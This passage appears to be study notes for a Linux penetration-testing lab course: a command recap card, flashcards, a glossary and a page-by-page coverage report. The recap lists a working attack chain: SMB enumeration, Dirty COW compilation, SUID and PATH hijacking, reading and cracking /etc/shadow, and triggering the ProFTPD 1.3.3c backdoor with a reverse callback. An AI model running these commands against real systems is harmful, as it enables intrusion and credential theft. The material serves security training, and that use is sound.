smbclient -L //10.10.10.5 -N                          # null session [3.8]
smbmap -H 10.10.10.5 -u admin -p password1            # shares [3.9]
smbclient //10.10.10.5/admin -U admin                 # browse [3.10]
tar xzf flag.tar.gz && cat flag                       # extract [3.10]
enum4linux -a 10.10.10.5                              # users [3.11]
uname -a                                              # kernel [3.12]
./linux-exploit-suggester.sh                          # candidates [3.13]
gcc -pthread dirty.c -o dirty -lcrypt                 # compile [3.14]
ssh-keygen -f ~/.ssh/known_hosts -R 10.10.10.5        # forget key [3.14]
crontab -l                                            # my jobs [3.15]
cat /etc/crontab                                      # system jobs [3.15]
grep -rnw /usr -e "/home/student/message"             # find script [3.16]
sudo -l                                               # check sudo [3.16]
find / -perm -4000 -type f 2>/dev/null                # SUID [3.17]
file welcome && strings welcome                       # inspect [3.17]
rm greetings && cp /bin/bash greetings && ./welcome   # hijack [3.18]
cat /etc/shadow                                       # hashes [3.19]
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt  # crack [3.19]
hashcat -m 1800 hash.txt /usr/share/wordlists/rockyou.txt  # GPU [3.19]
msfconsole -q                                         # start msf [3.20]
use exploit/unix/ftp/proftpd_133c_backdoor            # module [3.20]
set RHOSTS 10.10.10.5                                 # target [3.20]
set LHOST 10.10.14.2                                  # callback [3.20]
exploit                                               # run [3.20]
printf 'HELP ACIDBITCHEZ\r\n' | nc 10.10.10.5 21      # manual [3.20]
nc 10.10.10.5 6200                             # backdoor shell [3.20]
sessions -u 1                                         # upgrade [3.21]
use post/linux/gather/hashdump                        # hashdump [3.21]
set SESSION 2                                         # pick session [3.21]
run                                                   # dump [3.21]
nmap --script vuln -p 21 10.10.10.5                   # confirm [3.22]
exploit -z                                            # background [3.22]
use auxiliary/analyze/crack_linux                     # cracker [3.23]
set SHA512 true                                       # enable type [3.23]
run                                                   # crack [3.23]
```

### Flashcards

```text
Q: Port for Samba? | A: 445
Q: Port for SSH? | A: 22
Q: Port for FTP control? | A: 21
Q: Shellshock CVE? | A: CVE-2014-6271
Q: Shellshock trigger string? | A: () { :; };
Q: Shellshock delivery path? | A: CGI script run by Bash
Q: Nmap Shellshock script? | A: http-shellshock
Q: Script arg for the CGI path? | A: http-shellshock.uri
Q: Hydra flag for a user file? | A: -L
Q: Hydra flag for one user? | A: -l
Q: Hydra flag for a password file? | A: -P
Q: Hydra flag for parallel tasks? | A: -t
Q: Hydra service keyword for SMB? | A: smb
Q: Tool that maps SMB shares? | A: smbmap
Q: FTP-like SMB client? | A: smbclient
Q: enum4linux flag for everything? | A: -a
Q: enum4linux flag for RID cycling? | A: -r
Q: SID prefix for Unix users? | A: S-1-22-1
Q: SID prefix for Unix groups? | A: S-1-22-2
Q: Dirty COW CVE? | A: CVE-2016-5195
Q: Dirty COW exploit that adds a user? | A: 40839
Q: User added by exploit 40839? | A: firefart
Q: gcc flag for threads? | A: -pthread
Q: gcc flag for crypt? | A: -lcrypt
Q: Time fields before a cron command? | A: 5
Q: Who runs a cron job's command? | A: The crontab owner
Q: SUID octal value? | A: 4000
Q: find flag for SUID files? | A: -perm -4000
Q: Shadow prefix for SHA-512? | A: $6
Q: Shadow prefix for MD5? | A: $1
Q: Backdoored ProFTPD version? | A: 1.3.3c
Q: ProFTPD backdoor trigger? | A: HELP ACIDBITCHEZ
Q: Port of the backdoor shell? | A: 6200
Q: Command to upgrade a shell? | A: sessions -u <id>
Q: Post module for Linux hashes? | A: post/linux/gather/hashdump
Q: Module that cracks Linux hashes? | A: auxiliary/analyze/crack_linux
Q: Option to enable SHA-512 cracking? | A: set SHA512 true
Q: Metasploit flag to background a session? | A: -z
```

## 8. Glossary

- **Apache:** the most common open source web server. Runs CGI scripts,
  which is how Shellshock becomes remotely reachable.
- **Auxiliary module:** a Metasploit module that does not need a session.
  It scans, fuzzes, or processes data, such as `crack_linux`.
- **Bash:** the Bourne Again Shell, the default command interpreter on
  most Linux systems. The Shellshock bug lives in its function parser.
- **CGI:** Common Gateway Interface. A rule that lets a web server run a
  program per request and return its output.
- **Cron:** the Linux time-based scheduler. Runs commands at fixed times.
- **Crontab:** the file that lists cron jobs. Five time fields, then a
  command. System crontabs add a user field.
- **CVE:** Common Vulnerabilities and Exposures. A public identifier for
  one security flaw, for example CVE-2014-6271.
- **Dirty COW:** CVE-2016-5195. A kernel race condition that lets a user
  write to a read-only file.
- **enum4linux:** a script that wraps Samba tools to list users, groups,
  shares, and password policy over SMB.
- **Exploit:** code or a command sequence that turns a vulnerability into
  an effect, usually a shell.
- **firefart:** the UID 0 account that exploit 40839 adds to `/etc/passwd`.
- **FTP:** File Transfer Protocol. Port 21 for control, a second
  connection for data. Sends credentials in clear text.
- **GTFOBins:** a catalogue of standard Unix binaries and how to abuse
  them when they are SUID or run with sudo.
- **Hash:** a one-way fingerprint of a password. You cannot reverse it,
  but you can guess the input and compare.
- **hashdump:** the Metasploit post module that reads `/etc/shadow` and
  writes an unshadowed file.
- **Hydra:** a fast network login cracker that supports FTP, SSH, SMB, and
  many other protocols.
- **Kernel:** the core of the operating system. Enforces permissions and
  talks to hardware. A kernel bug can give root.
- **LHOST:** the Metasploit option for your own address, the one a reverse
  payload connects back to.
- **Meterpreter:** an in-memory Metasploit agent with file, process, and
  network features. Needed by most post modules.
- **NSE:** Nmap Scripting Engine. Runs Lua scripts such as
  `http-shellshock` and `ftp-proftpd-backdoor`.
- **passwd:** `/etc/passwd`, the world-readable account list. The `x` in
  field two points at the shadow file.
- **PATH:** the environment variable that lists directories the shell
  searches for a command. A relative call can be hijacked through it.
- **Payload:** the code that runs after an exploit succeeds, for example
  `cmd/unix/reverse`.
- **Post module:** a Metasploit module that runs against an existing
  session, such as `post/linux/gather/hashdump`.
- **ProFTPD:** an FTP server. Version 1.3.3c shipped with a backdoor.
- **RHOSTS:** the Metasploit option for the target address or range.
- **RID cycling:** guessing relative identifiers one by one to list
  accounts that SMB did not intend to reveal.
- **Samba:** the Linux implementation of SMB. Lets Windows clients reach
  Linux shares on port 445.
- **Session:** an open connection to a target in Metasploit. A shell or a
  Meterpreter agent.
- **Shadow:** `/etc/shadow`, the root-only file that holds password
  hashes.
- **Shellshock:** CVE-2014-6271. Bash runs commands that follow a
  function definition in its environment.
- **SID:** Security Identifier. A unique ID for a user, group, or domain.
  `S-1-22-1` is Unix users, `S-1-22-2` is Unix groups.
- **smbclient:** the Samba client with an FTP-like prompt for browsing
  shares.
- **SMBMap:** a tool that lists SMB shares and the permissions your
  account has on each.
- **SSH:** Secure Shell. Encrypted remote login on port 22. Replaced
  Telnet.
- **SUID:** Set Owner User ID. A file permission that runs the program as
  the file's owner.
- **Suggester:** a script that maps a kernel version to public exploits.
  `linux-exploit-suggester` is the one in this module.
- **UID:** user identifier. UID 0 is root.
- **UNC path:** the `//host/share` format used to address an SMB share.
- **Wordlist:** a file of candidate passwords or usernames used by
  cracking and brute-force tools.

## 9. Coverage Report

### Page map

| Page | Topic | Block |
|------|-------|-------|
| 1 | Frequently exploited Linux services | 3.1 |
| 2 | Service table, Shellshock start | 3.1, 3.2 |
| 3 | Shellshock theory, CGI, exploitation | 3.2 |
| 4 | Page source, gettime.cgi, Nmap script | 3.3, 3.4 |
| 5 | HTTP request and response, FTP theory | 3.5, 3.6 |
| 6 | Hydra FTP, SSH theory | 3.6, 3.7 |
| 7 | Hydra SSH, Samba theory | 3.7, 3.8 |
| 8 | Samba tools, Hydra SMB, smbmap | 3.8, 3.9 |
| 9 | smbclient session, flags, enum4linux help | 3.10, 3.11 |
| 10 | enum4linux run, users and groups | 3.11 |
| 11 | Kernel exploitation method, suggester | 3.12, 3.13 |
| 12 | Meterpreter sysinfo, getuid, shell | 3.12 |
| 13 | Suggester output, Dirty COW entries | 3.13 |
| 14 | Rename and compile Dirty COW | 3.14 |
| 15 | SSH key reset, firefart login, cron theory | 3.14, 3.15 |
| 16 | Cron theory, misconfigured cron jobs | 3.15 |
| 17 | whoami, groups, passwd, crontab -l | 3.15 |
| 18 | Writable script, overwrite, sudo -l | 3.16 |
| 19 | Flag, root crontab, SUID theory | 3.16, 3.17 |
| 20 | SUID factors, user context | 3.17 |
| 21 | file, strings, greetings hijack, shadow | 3.17, 3.18 |
| 22 | Linux password hashes, $n table | 3.19 |
| 23 | Nmap ProFTPD, Metasploit backdoor | 3.20 |
| 24 | Session upgrade, hashdump, search | 3.21 |
| 25 | vuln script, clean exploit with -z | 3.22 |
| 26 | Hashdump warning, crack_linux result | 3.23 |

### [UNCLEAR] items

1. **Page 2, bottom edge.** The slide is cut mid-bullet. Best reading,
   confirmed by the full copy on page 3: the CGI bullet continues with
   "arbitrary commands on the Linux system, after which the output is
   displayed to the client".
2. **Page 4, Nmap command.** The line wraps after `/gettin` and continues
   with `cgi"`. Joined here as `/gettime.cgi`. Certain.
3. **Page 9, enum4linux help.** The help text ends at `-k user` at the
   bottom of the window. Any further options are not visible and are not
   reproduced.
4. **Page 13, suggester output.** The list continues below the window.
   Only the visible entries are reproduced. The `[CVE-2013-2094]
   perf_swevent` entry is cut after its name.
5. **Page 18, bottom edge.** The last output line is cut. Best reading,
   uncertain: the `ls` of `/root` showing `flag`.
6. **Page 19, top edge.** The first line is cut and ends with `flag`
   highlighted. Best reading, uncertain: the same `ls` output from page
   18, scrolled.
7. **Page 21, strings dump.** The dump includes many ELF and compiler
   artefacts. Only the entries that carry lesson content are reproduced.
   The elision is marked in the source.
8. **Page 24, search table.** The left edge of every row is cut by the
   window. Rows 11 to 17 are reproduced as visible, with descriptions
   shortened.
9. **Page 24, stager payload.** The base64 blob is about 2 KB and is
   elided in the source. The surrounding command, the decode chain, and
   the `Output: "[1] 38"` line are reproduced.

### Items to double check

1. **Page 2, "over 80 percent of web servers".** This is the course
   figure. Current surveys put Apache lower, with nginx close behind.
   The figure is kept as printed because the notes win for content.
2. **Page 6, `anon'` username.** The trailing apostrophe is kept as
   printed. It may be a display artefact of the terminal font. Try the
   name with and without it.
3. **Page 9, two different flags.** `a1157f23d040fb4bc6f9a7277de65bf7`
   is in `~/flag` on the attacker box. `2727069bc058053bd561ce372721c92e`
   is inside `flag.tar.gz` from the share. They are two different files,
   not a conflict.
4. **Page 15, `sudo: unknown user: root`.** This is the expected side
   effect of exploit 40839 replacing the root line in `/etc/passwd`. It
   is explained in block 3.14 and is not a failed exploit.
5. **Page 26, incompatible session warning.** The hashdump module warns
   that the session platform is `unix` rather than `Linux`, then dumps
   the hash anyway. Explained in block 3.23. Do not stop at the warning.
6. **Page 13, bracketed tags.** The suggester prints
   `[ ubuntu=16.04|14.04|12.04 ]` with brackets. Kept as printed.
7. **Page 21, `gid=999(student)` after SUID.** Correct behaviour. SUID
   changes the effective user ID, not the group. Not an error.
8. **Page 25, hostname versus IP.** The command uses `demo.ine.local` and
   the output reports `192.70.114.3`. That is DNS resolution, not a
   conflict.

### Coverage confirmation

Every page from 1 to 26 is mapped above. Every service, tool, command,
flag, path, port, hash, and output line in the source appears in exactly
one concept block, next to its theory. The three chained scenarios reuse
those blocks without re-explaining them. The recap card repeats commands
only as one-liners with block pointers.

Nothing in the screenshots was skipped. Values are kept exactly as
printed, including the two flags, the `anon'` username, the `777` mode,
the `*/01` schedule, and the full root hash. Outside knowledge is labelled
`ADDED CONTEXT` in blocks 3.13 and 3.14. Uncertain readings are labelled
in the list above.
